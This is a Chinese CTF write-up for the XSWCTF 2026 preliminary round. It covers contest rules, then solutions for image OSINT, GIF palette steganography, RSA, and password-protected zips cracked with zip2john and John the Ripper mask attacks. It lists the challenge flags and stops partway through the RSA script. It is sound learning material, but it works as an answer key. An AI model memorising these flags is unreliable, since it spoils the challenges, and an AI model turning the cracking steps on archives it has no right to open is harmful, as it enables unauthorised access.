# [个人团队] XSWCTF2026初赛的Writeup（probie）

> **2026年11月07日21:00 ~ 2026年11月13日21:00**
>
> **比赛地址：http://115.231.235.113:40000/games/2/challenges**
>
> **复现地址：http://115.231.235.113:40000/games/2/challenges**

> 欢迎来到 XSWCTF 2026 初赛！
>
> 本次比赛由 **中山大学、华南师范大学、暨南大学** 联合举办，旨在培养同学们对网络安全竞赛的兴趣，寻找对网络安全技术感兴趣的小伙伴们，为战队纳新挖掘优秀人才，注入新生力量。
>
> 初赛，参上！
>
> **`Hack for fun not for profit.`**
>
> ## 一、赛事概览
>
> - **比赛时间**：北京时间 **2026 年 11 月 13 日 21:00** 至 **2026 年 11 月 15 日 21:00**，共 48 小时
> - **比赛形式**：三人组队线上解题赛（Jeopardy）
> - **平台地址**：[https://xswctf.candlest.cc](https://xswctf.candlest.cc/)
>
> ## 二、报名说明
>
> - 本次比赛 **仅限大一、大二、研一** 同学组队参加。
> - 报名前请在「个人资料」中填写 **真实姓名 + 学号**，否则不予审核通过。
> - 请选择自己所在学校的分组，并填写对应邀请码：
> - **中山大学**
> - **华南师范大学**
> - **暨南大学**
>
> > 邀请码请向所在学校负责人获取。
>
> 报名截止：**2026 年 11 月 13 日 09:00**（与热身赛同期结束报名）
>
> ## 三、赛制与计分
>
> 1. 采用动态分值，每道题目的分值会随着通过人数的增加而减少，减少的速度与题目预设难度相关。
> 2. 最终排名根据总分确定，在得分相同的情况下，越早达到这一分值的队伍排名越高。
> 3. 前三支成功解题的队伍将会获得基于当前题目分值的加分奖励，比例分别为 5%，3% 和 1%。
> 4. 本次比赛中，同一队伍最多开启 **三个** 容器实例。
> 5. 本次比赛中有**新生专属**的特殊题目，**仅限**26级新生作答，非26新生不可作答！
>
> ## 四、Flag 格式
>
> 比赛中的 flag 可能是下面几种形式，**它们都是正常的 flag**：
>
> - `xswctf{...}`
> - `XSWCTF{...}`
> - `flag{...}`
> - `FLAG{...}`
>
> 提交时请整段复制，注意大小写和括号，不要自行添加空格或换行。
>
> ## 五、诚信比赛承诺书
>
> 各位同学，你们好！继续比赛我们将认为你已知悉并同意下列事项：
>
> 1. 选手应该只针对特定题目进行合理测试，不应该攻击比赛平台（即本网站）。做题过程中可以合理进行自动化尝试，可以利用题目漏洞解题，但不可以利用比赛平台漏洞、恶意干扰比赛正常运行。
>
> 2. 本比赛为三人组队线上赛，所有题目都可以独立完成，即使看起来似乎不可能。比赛完全结束前，无论出于何种理由和目的，以下行为均属于作弊行为：
>
>    - 和他人讨论题目相关信息；
>    - 向他人提供题目相关信息；
>    - 使用他人提供或泄露的题目相关信息；
>
>    > **他人：** 包括但不限于同学、室友等，但主办方，裁判组及出题人除外。 **题目相关信息：** 包括但不限于队伍 token、题目附件、题目链接、解题提示、解题思路、题目答案等。
>
> 3. 我们给予参赛选手极高的信任，但裁判组有权通过其他证据及风控系统数据判定选手的作弊行为，有权取消作弊选手的参赛资格并予以公示。
>
> 4. 如果参赛选手不确定某个行为是否属于上述作弊行为的例外情况，可以向主办方，裁判组及出题人咨询，不可以直接尝试。
>
> 5. 如果参赛选手发现比赛作弊现象，应该拒绝参与并告知裁判组。
>
> ## 六、比赛规则
>
> 1. 本次比赛为三人组队赛。
> 2. 禁止不同参赛队伍合作，或者共享 `flag` 字符串、题目提示等任何比赛相关信息。
> 3. 禁止在比赛中妨碍其他选手解题，例如对题目环境进行破坏从而导致他人无法正常作答。
> 4. 禁止往比赛平台发送大量流量，**没有任何题目需要使用扫描器**。
> 5. 禁止对提交的 `flag` 进行爆破，平台对提交有速率限制。
> 6. 比赛结束后所有选手需要在 **24 小时内** 提交 WriteUp 至平台。
> 7. 获奖选手必须提交 **完整的解题报告**（AI辅助解题需要附上完整的对话记录，详见下方第七项），不提交者视为放弃参赛成绩。
> 8. 若发现比赛平台存在漏洞，请务必向我们报告。
> 9. 参赛选手如有任何违规行为，将被取消比赛成绩和参赛资格，并可能加入长期禁赛黑名单。
> 10. 比赛主办方有权修改包括赛题、规则等一切事项，比赛解释权归主办方所有。
>
> ------
>
> ## 七、AI 协助分级规则
>
> > 赛题分级会标记在赛题描述中
>
> 为进一步规范 AI 工具在本次比赛中的使用，兼顾公平性与题目挑战性，组委会引入 AI 协助分级规则，具体如下：
>
> | 等级 | 允许范围                                   | 禁止行为                                                     |
> | ---- | ------------------------------------------ | ------------------------------------------------------------ |
> | A0   | 全程禁止使用任何 AI 工具                   | 以任何方式借助 AI 参与分析、编写或调试解题相关内容           |
> | A1   | 允许 AI 用于资料查询、概念解释、一般性咨询 | 向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题 |
> | A2   | 允许不受限制地使用各类 AI 工具             | 无额外禁止行为（仍须遵守本次比赛的其他全部规则）             |
>
> 选手须在 Writeup 中说明所使用的 AI 工具及其主要用途（可简要描述），并同时遵守以下要求：
>
> - 解题关键思路必须完整呈现，由选手以清晰、简明的语言自主撰写；
> - **禁止**直接复制粘贴 AI 的原始输出内容或其截图作为解题过程展示；
> - **必须**提供获取到 flag 的即时性截图，包括必要的交互过程、脚本运行输出等关键信息；
> - 关键解题流程与核心脚本须由选手独立编写，可在此基础上使用 AI 优化文字表述、编写注释等。
>
> ### 使用 AI 的题目需附对话记录
>
> 在 **A1 / A2** 题目中使用了 AI 工具的队伍，提交 Writeup 时须一并附上与 AI 的完整对话记录；以 Claude Code 为例，可用 `/export` 导出会话，或保留 `~/.claude/projects/` 下对应的 `.jsonl` 文件。
>
> 如队伍被认定违反上述 AI 协助分级规则，裁判组有权视情节轻重**取消其部分或全部比赛成绩**，本规则的最终解释权归裁判组所有。

---



# Challenges



## Misc



### 比赛详情【新生专属】（probie）

#### 题目介绍

> **Author:** Binbin
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> ‌‌‌‌‌﻿‍‍看我干嘛‌‌‌‌‌﻿‌‬‌‌‌‌‌﻿‌﻿，‌‌‌‌‌﻿‍‌‌‌‌‌‌﻿‌‌‌‌‌‌‌﻿‍﻿‌‌‌‌‌﻿‌‌‌‌‌‌‌﻿‍‌‌‌‌‌‌﻿‍‌看比赛详情啊。
> （注意：本题不设置三血奖励，只是为了让你认真阅读比赛须知）

---

#### 解题过程

##### 1. 查找平台

根据往年的经验，Flag应该是藏在平台里

初赛首页翻到最底下看到

```shell
敢不好好看比赛详情？头给你打飞！
ZmxhZ++8mlhTV0NURntINChrX0Ywcl9GVW5fbk90X0YwUl9wUjBmMVQhISF9
```

##### 2. Base64解码

```shell
flag：XSWCTF{H4(k_F0r_FUn_nOt_F0R_pR0f1T!!!}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{H4(k_F0r_FUn_nOt_F0R_pR0f1T!!!}
```



### OSINT-第一集-快来解救彬彬！【新生专属】（probie）

#### 题目介绍

> **Author:** 彬
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 重生之我是龙国特工奉命解救被绑架的彬彬教授‌‌‌‌‌﻿‬‌。 ‌‌‌‌‌﻿‌﻿
> 你好，我是GZ‌‌‌‌‌﻿‌﻿将军，传说彬彬教授手里有着全球最机密的文件，‌‌‌‌‌﻿‌‬同时也是这个宇宙的最终答案——灭霸全家人的名字，是的，‌‌‌‌‌﻿‌‬彬彬教授他真的破解出来了。‌‌‌‌‌﻿‍‬但现在彬彬被可恶的肉克西（roxy）‌‌‌‌‌﻿‌‬抓走了！好在他趁肉可西不注意偷偷留下了一点线索：一张‌‌‌‌‌﻿‬‍...‌‌‌‌‌﻿‌‬...‌‌‌‌‌﻿‍‬酒起子的照片？总而言之，龙国的国运现在就在你的手里，帮助我们救出彬彬教授吧！
> （以上均为彬彬梦话，与解题无关，不必在意。）
>
> flag格式：XSWCTF{彬彬拍照时所在建筑的名称}

---

#### 解题过程

##### 1. 查看图片

查看属性 -> 没经纬度

查看画面 -> 东方明珠，还有那个像开瓶器一样的东西

##### 2. 百度搜图

上传图片文件到百度搜图

```html
https://graph.baidu.com/pcpage/index?tpl_from=pc
```

看到**我的汽车之家**中有一张相似的照片

点开发现是一篇游记帖子，根据帖子内容得知这是**黄埔大桥**

下面附上帖子链接

```html
https://club.autohome.com.cn/bbs/threadowner/2922ee187d99efc8/105924404-1.html
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{黄埔大桥}
```



### OSINT-第二集-继续解救彬彬！（probie）

#### 题目介绍

> **Author:** 林三
> **Difficulty:** Medium
>
> <details style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 重生之我是龙国特工奉命解救被绑架的彬彬教授。 ‌‌‌‌‌ ﻿ ‌ ﻿
> 多亏了你，GZ将军可以秘密联络彬彬教授了。
> “‌‌‌‌‌﻿‌‬不是，‌‌‌‌‌﻿‍‍你扎啤吧，什么叫你发的照片是20个小时前的？20个小时，‌‌‌‌‌﻿‍﻿坐汽车都到县城了，坐火车都到北京了，‌‌‌‌‌﻿‬‌坐飞机都到美国‌‌‌‌‌﻿‬‍......行行行，我让特工再找你去。”
> 哈哈哈不小心让你听到了。‌‌‌‌‌﻿‌‬新任务‌‌‌‌‌﻿‍‬！继续找出彬彬教授！哦对了，我有没有告诉过你彬彬是个丢三落四还带点傲慢的人。 ‌‌‌‌‌﻿‬‌‌‌‌‌‌﻿‍﻿ （以上不全为彬彬梦话，部分与解题有点关，需要稍微在意。）
>
> flag格式：XSWCTF{彬彬拍照时旁边风景区的名称}

---

#### 解题过程

##### 1. 修复图片

① 插入 png 头 `89 50 4E 47 0D 0A 1A 0A`

② 插入文件结尾 `00 00 00 00 49 45 4E 44 AE 42 60 82`

③ 修复高度

④ 倒转图片

##### 2. 查看图片

看到指示牌

```shell
G20
盐池 宁东 银川
```

定位到盐池县附近

##### 3. 看太阳

猜测时间是傍晚，太阳在西边落下

猜测高速当前是东南向西北延申

定位到对应的高速路段附近

##### 4. 尝试景点

尝试了几个经典后得到**定边盐湖风景区**

---

#### 题目答案

##### Flag

```flag
XSWCTF{定边盐湖风景区}
```



### OSINT-第三集-还是解救彬彬！（probie）

#### 题目介绍

> **Author:** 木木叁
> **Difficulty:** Hard
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 重生之我是龙国特工奉命解救被绑架的彬彬教授。
> 他妹妹的，这个肉克西把我们全都耍了，上一集的照片由于没有加密被肉克西调换了，‌‌‌‌‍‌‬‌但是彬彬教授这一次做了十足的功夫，肉克西绝对打不开，当然我们也打不开了.‌‌‌‌‍‬﻿﻿.....但是‌‌‌‌‍﻿‍‬！我们相信你的实力，你一定可以打开这个压缩包并找出最后的图片并获取教授的位置！加油啊‌‌‌‌‍‬﻿﻿，打CTF的..‌‌‌‌‍﻿‌‬.啊不，‌‌‌‌‍‍‌‬龙国特工！‌‌‌‌‌‬﻿‬‌‌‌‌‌﻿‌‬‌‌‌‌‌﻿‌‍‌‌‌‌‌﻿‍‌
> （以上不全为彬彬梦话，部分与解题有点关，需要稍微在意。）
>
> flag格式：XSWCTF{彬彬拍照时的纬度_彬彬拍照时的经度_彬彬拍照时的海拔}
> 例如：XSWCTF{123.456°N_123.456°E_123.456M}
> （经纬度和海拔保留小数点后6位）

---

#### 解题过程

##### 1. 查看文件

`奇怪的东西.txt`

```shell
Q??????R
收到！暴力了啊！
```

**分析**

- 真加密
- 暴力破解

##### 2. 暴力破解

```shell
zip2john misc3.zip > zip.hash
```

```shell
misc3.zip/»úÃÜÎÄ¼þ.txt:$pkzip$1*1*2*0*11be*b35b6*9833701*0*4...省略
```

```shell
john --mask=Q?d?d?d?d?d?dR zip.hash
```

```shell
Warning: invalid UTF-8 seen reading zip.hash
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 10 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Q330133R         (misc3.zip/�����ļ�.txt)     
1g 0:00:00:00 DONE (2026-11-13 09:51) 25.00g/s 8704Kp/s 8704Kc/s 8704KC/s Q165423R..Q780693R
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

拿到解压密码**Q330133R**

##### 3. 查看文件

`机密文件.txt`

```shell
灭霸的全家姓名灭霸的爸爸灭建国灭霸的妈妈灭桂芬灭霸的爷爷灭国栋灭霸的奶奶灭翠花灭霸的弟弟灭大军灭霸的姐姐灭桂花灭霸的哥哥灭火器灭霸的妹妹灭子涵灭霸的伯伯灭远志灭霸的伯母灭秀兰灭霸的婶婶灭玉英灭霸的舅舅灭蚊拍灭霸的姨夫灭志强灭霸的姨母灭莲花灭霸的表哥灭鼠器灭霸的表姐灭冬梅灭霸的表弟灭小强灭霸的表妹灭晓丽灭霸的外公灭富贵灭霸的外婆灭彩霞灭霸的堂弟灭狗蛋灭霸的堂妹灭小春灭霸的堂姐灭大春灭霸的堂哥灭狗剩灭霸的表姨灭喜凤灭霸的表叔灭国伟灭霸的姑爷灭立业


灭霸的全家姓名灭霸的爸爸灭建国灭霸的妈妈灭桂芬灭霸的爷爷灭国栋灭霸的奶奶灭翠花灭霸的弟弟灭大军灭霸的姐姐灭桂花灭霸的哥哥灭火器灭霸的妹妹灭子涵灭霸的伯伯灭远志灭霸的伯母灭秀兰灭霸的婶婶灭玉英灭霸的舅舅灭蚊拍灭霸的姨夫灭志强灭霸的姨母灭莲花灭霸的表哥灭鼠器灭霸的表姐灭冬梅灭霸的表弟灭小强灭霸的表妹灭晓丽灭霸的外公灭富贵灭霸的外婆灭彩霞灭霸的堂弟灭狗蛋灭霸的堂妹灭小春灭霸的堂姐灭大春灭霸的堂哥灭狗剩灭霸的表姨灭喜凤灭霸的表叔灭国伟灭霸的姑爷灭立业


灭霸的全家姓名灭霸的爸爸灭建国灭霸的妈妈灭桂芬灭霸的爷爷灭国栋灭霸的奶奶灭翠花灭霸的弟弟灭大军灭霸的姐姐灭桂花灭霸的哥哥灭火器灭霸的妹妹灭子涵灭霸的伯伯灭远志灭霸的伯母灭秀兰灭霸的婶婶灭玉英灭霸的舅舅灭蚊拍灭霸的姨夫灭志强灭霸的姨母灭莲花灭霸的表哥灭鼠器灭霸的表姐灭冬梅灭霸的表弟灭小强灭霸的表妹灭晓丽灭霸的外公灭富贵灭霸的外婆灭彩霞灭霸的堂弟灭狗蛋灭霸的堂妹灭小春灭霸的堂姐灭大春灭霸的堂哥灭狗剩灭霸的表姨灭喜凤灭霸的表叔灭国伟灭霸的姑爷灭立业
...
省略
```

**分析**

- 它循环了一些文本
- 然后唯一有变化的是文本之间空的行数，有一行的，也有两行的
- 猜测是0和1的二进制关系
- 先简单写一个脚本看看0和1的数量

##### 4. 计数脚本

```python
def count(text):
    one = 0
    two = 0
    i = 0
    n = len(text)
    while i < n:
        if i + 2 < n and text[i] == '\n' and text[i+1] == '\n' and text[i+2] == '\n':
            two += 1
            i += 3
        elif i + 1 < n and text[i] == '\n' and text[i+1] == '\n':
            one += 1
            i += 2
        else:
            i += 1
    return one, two


if __name__ == "__main__":
    with open("机密文件.txt", "r", encoding="utf-8") as f:
        text = f.read()
        
    one, two = count(text)
    print(f"one: {one}")
    print(f"two: {two}")
```

```shell
one: 549
two: 540
```

**分析**

- 549+540=1089
- 1089=33*33
- 是一个标准的二维码
- 把空两行记为黑，空一行记为白
- 用豆包写个脚本

##### 5. 二进制还原二维码脚本(豆包)

```python
from PIL import Image

text = open("机密文件.txt", encoding="utf-8").read()
lines = text.split("\n")

idx = [i for i, l in enumerate(lines) if l.strip()]
gaps = [b - a - 1 for a, b in zip(idx, idx[1:])]

bits = [1 if g == 2 else 0 for g in gaps]
assert len(bits) == 1089

N = 33
im = Image.new("1", (N, N))
for r in range(N):
    for c in range(N):
        im.putpixel((c, r), bits[r * N + c])

im = im.resize((N * 12, N * 12), Image.NEAREST)
im.save("qrcode.png")
print("saved qrcode.png, bits =", len(bits))
```

##### 6. 扫码

扫码得到链接

```shell
https://qr61.cn/of0IxI/qXdrGBN
```

下载得到**线索.HEIC**

##### 7. 提取线索信息(豆包)

```python
import pillow_heif
from PIL import Image
import piexif

pillow_heif.register_heif_opener()          # 让 Pillow 能识别 HEIC

im = Image.open("线索.HEIC")
exif_bytes = im.info["exif"]                # EXIF 原始字节块
ex = piexif.load(exif_bytes)
gps = ex["GPS"]

def dms(coord, ref):
    d, m, s = coord
    dec = d[0]/d[1] + (m[0]/m[1])/60 + (s[0]/s[1])/3600
    return -dec if ref in ("S", "W") else dec

lat = dms(gps[piexif.GPSIFD.GPSLatitude],
          gps[piexif.GPSIFD.GPSLatitudeRef].decode())
lon = dms(gps[piexif.GPSIFD.GPSLongitude],
          gps[piexif.GPSIFD.GPSLongitudeRef].decode())

alt = gps[piexif.GPSIFD.GPSAltitude][0] / gps[piexif.GPSIFD.GPSAltitude][1]
if gps.get(piexif.GPSIFD.GPSAltitudeRef, 0) == 1:   # 1 = 海平面以下
    alt = -alt

print(f"{lat:.6f}°{gps[1].decode()}  {lon:.6f}°{gps[3].decode()}  {alt:.6f}M")
```

| 项目 | 原始度分秒 / 原始值 |
| ---- | ------------------- |
| 纬度 | 37°3′59.79″ N       |
| 经度 | 108°7′34.92″ E      |
| 海拔 | 1856227 / 1339 m    |

##### 8. 计算答案

纬度 = 37 + 3 / 60 + 59.79 / 3600 ≈ 37.066608°N

经度 = 108 + 7 / 60 + 34.92 / 3600 ≈ 108.126367°E

海拔 ≈ 1386.278566M

37.066608°N_108.126367°E_1386.278566M

---

#### 题目答案

##### Flag

```flag
XSWCTF{37.066608°N_108.126367°E_1386.278566M}
```



### 低压危险（probie）

#### 题目介绍

> **Author:** comyugetsu
> **Difficulty:** Medium
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 真正重要的东西，肉眼是看不到的。 ——比企谷八幡

---

#### 解题过程

##### 1. 查看文件

`8number.txt`

```shell
PK...
```

压缩包的文件头

文件后缀改成`.zip`

##### 2. 查看压缩包

真加密

根据文件名提示`8number = 密码是八个纯数字`

##### 3. 破解压缩包密码

```shell
zip2john 8number.zip > 8number.hash
```

```shell
...
```

```shell
john --mask=?d?d?d?d?d?d?d?d 8number.hash
```

```shell
91827364
```

拿到压缩包密码：**91827364**

##### 4. 解压查看文件

`flag.gif`

```shell
不是文件隐藏
不是帧隐藏
不是LSB
```

**winhex**查看hex

在最底下找到这个

```shell
Oops!flag is not here! flag is in Global Color Table,you must learn sth about the palette.
```

**分析**

- Global Color Table = 全局调色板
- 这是**EzStego**隐写，可直接套公式用**EzStego**工具，但是目前这个工具在CSDN上要收费，Github仓靠删了
- 我们也可用另两种方案替代
- 一，AI直接嗦出来
- 二，**CyberChef**

##### 5. CyberChef解EzStego隐写

上传flag.gif

然后调用工具库

```shell
1. [Take bytes] [Start:13] [Length:768]
2. [To Binary] [Delimiter:Space] [Byte Length:8]
3. [Find / Replace] [Find:[01]{7}([01])] [Replace:$1] [勾选:Global match] [勾选:Multiline matching]
4. [From Binary] [Delimiter:Space] [Byte Length:8]
```

```shell
XSWCTF{g1f_pAl3ttE_1sb_1s_fUn!11}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{g1f_pAl3ttE_1sb_1s_fUn!11}
```



## Crypto

### RSA--梦的起点【新生专属】（probie）

#### 题目介绍

> **Author:** Baymax
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> RSA，梦开始的第一步！

---

##### 1. 查看题目

```python
from Crypto.Util.number import *

p = getPrime(1024)
q = getPrime(1024)
n = p * q

e = 65537
phi = (p - 1) * (q - 1)
FLAG = b'XSWCTF{???????????}'
m = bytes_to_long(FLAG)

c = pow(m, e, n)

print(f"n = {n}")
print(f"e = {e}")
print(f"c = {c}")   
print(f"p = {p}")

# n = 12883738438770747840210208065912464780233864953394165509075084554346474202456325127491409297406029824456400352484597864341793781513166007779365438517910288750676753112650803766912526018294319351841023691931047840569664395457837107531325495163319487061586868898876158368357381457292523899643679098412776955610552748301399896685906344334128313351010558923637217325154597005978321129498186130571947694741816263432171372944184437206613707203890311859130434845268253747074797409803231984606401733653529774991968186214142305765481371534322957873263071900526991372833142515194049980724129646800590546573448878977853354310269
# e = 65537
# c = 7448088472097634003731053390121918583812461773957729837982459127086103969636060321306678498520389607782053530946839760173521507859957715460279369631546843810940319188995959201024142376441590522141734707552854160175615787321437810130166590803062639226149240192222988088204420535755281835783130495699772531774182794496976078604069546641790630501514004303586483719959278786767263740272283445139032907333388427372840912390788387669120770595602471541986727092229322268847850191486667987417734906761150980641092835161718664453831598516905774822066395377135032167426195984026092374887027365233211049639189375675342091065801
# p = 94340479238433412859585372847901476220479670235312599467879663238097525156598874191030427217492328443115867485810060767958460769108614052045652161975597844383916649009859241265617863544904176390558946183805776002451251797639915303288555000120085561175568244576522598098953844934225339782366900309883017872873
```

**分析**

- 标准的RSA

##### 2. 解密脚本

```python
n = 12883738438770747840210208065912464780233864953394165509075084554346474202456325127491409297406029824456400352484597864341793781513166007779365438517910288750676753112650803766912526018294319351841023691931047840569664395457837107531325495163319487061586868898876158368357381457292523899643679098412776955610552748301399896685906344334128313351010558923637217325154597005978321129498186130571947694741816263432171372944184437206613707203890311859130434845268253747074797409803231984606401733653529774991968186214142305765481371534322957873263071900526991372833142515194049980724129646800590546573448878977853354310269
e = 65537
c = 7448088472097634003731053390121918583812461773957729837982459127086103969636060321306678498520389607782053530946839760173521507859957715460279369631546843810940319188995959201024142376441590522141734707552854160175615787321437810130166590803062639226149240192222988088204420535755281835783130495699772531774182794496976078604069546641790630501514004303586483719959278786767263740272283445139032907333388427372840912390788387669120770595602471541986727092229322268847850191486667987417734906761150980641092835161718664453831598516905774822066395377135032167426195984026092374887027365233211049639189375675342091065801
p = 94340479238433412859585372847901476220479670235312599467879663238097525156598874191030427217492328443115867485810060767958460769108614052045652161975597844383916649009859241265617863544904176390558946183805776002451251797639915303288555000120085561175568244576522598098953844934225339782366900309883017872873

from Crypto.Util.number import *

q = n // p
phi_n = (p-1) * (q-1)

d = inverse(e, phi_n)

m = pow(c, d, n)
raw = long_to_bytes(m)

